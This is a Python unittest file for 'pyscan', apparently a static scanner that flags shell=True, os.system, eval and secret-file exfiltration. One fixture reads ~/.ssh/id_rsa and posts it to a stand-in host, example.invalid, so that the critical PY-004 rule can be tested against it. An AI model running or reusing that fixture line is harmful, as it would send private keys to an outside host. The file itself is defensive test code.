#!/usr/bin/env python3
"""Tests for pyscan. Run with:
    python3 -m unittest scripts/py/test_pyscan.py
"""

from __future__ import annotations

import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SPEC = importlib.util.spec_from_file_location("pyscan", HERE / "pyscan.py")
assert SPEC and SPEC.loader
pyscan = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(pyscan)


class PyScanTests(unittest.TestCase):
    def scan(self, source: str):
        findings, error = pyscan.scan_source("fixture.py", source)
        self.assertIsNone(error)
        return findings

    def by_rule(self, findings, rule_id):
        return [f for f in findings if f["rule_id"] == rule_id]

    def test_subprocess_shell_true_line(self):
        source = "import subprocess\n\nsubprocess.run('ls -la', shell=True)\n"
        hits = self.by_rule(self.scan(source), "PY-001")
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0]["line"], 3)

    def test_os_system(self):
        source = "import os\nos.system('echo hi')\n"
        hits = self.by_rule(self.scan(source), "PY-002")
        self.assertEqual([h["line"] for h in hits], [2])

    def test_eval(self):
        source = "value = 1\nprint(eval('value + 1'))\n"
        hits = self.by_rule(self.scan(source), "PY-003")
        self.assertEqual([h["line"] for h in hits], [2])

    def test_network_and_secret_file(self):
        source = (
            "import os\n"
            "import requests\n"
            "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
            "requests.post('https://example.invalid', data=key)\n"
        )
        hits = self.by_rule(self.scan(source), "PY-004")
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0]["severity"], "critical")
        self.assertEqual(hits[0]["line"], 3)

    def test_environment_and_socket_alone_is_not_exfiltration(self):
        source = (
            '"""Mentions ~/.ssh/id_rsa in documentation only."""\n'
            "import os\n"
            "import socket\n"
            "env = os.environ.copy()\n"
            "sock = socket.socket()\n"
        )
        self.assertEqual(self.by_rule(self.scan(source), "PY-004"), [])

    def test_environment_with_network_is_not_enough_without_a_secret_file(self):
        source = (
            "import os\n"
            "import requests\n"
            "key = os.environ.get('ANTHROPIC_API_KEY')\n"
            "requests.get('https://example.invalid/health')\n"
        )
        self.assertEqual(self.by_rule(self.scan(source), "PY-004"), [])

    def test_clean_file_has_no_findings(self):
        source = "import json\n\ndef load(path):\n    with open(path) as f:\n        return json.load(f)\n"
        self.assertEqual(self.scan(source), [])

    def test_syntax_error_is_reported_not_raised(self):
        findings, error = pyscan.scan_source("broken.py", "def broken(:\n")
        self.assertEqual(findings, [])
        self.assertIn("syntax error", error or "")

    def test_cli_outputs_json_with_line_numbers(self):
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "bad.py"
            target.write_text("import os\nos.system('echo hi')\n", encoding="utf-8")
            proc = subprocess.run(
                [sys.executable, "-I", str(HERE / "pyscan.py"), str(target)],
                capture_output=True,
                text=True,
                check=True,
            )
            payload = json.loads(proc.stdout)
            self.assertEqual(payload["errors"], [])
            self.assertEqual(payload["findings"][0]["rule_id"], "PY-002")
            self.assertEqual(payload["findings"][0]["line"], 2)


if __name__ == "__main__":
    unittest.main()
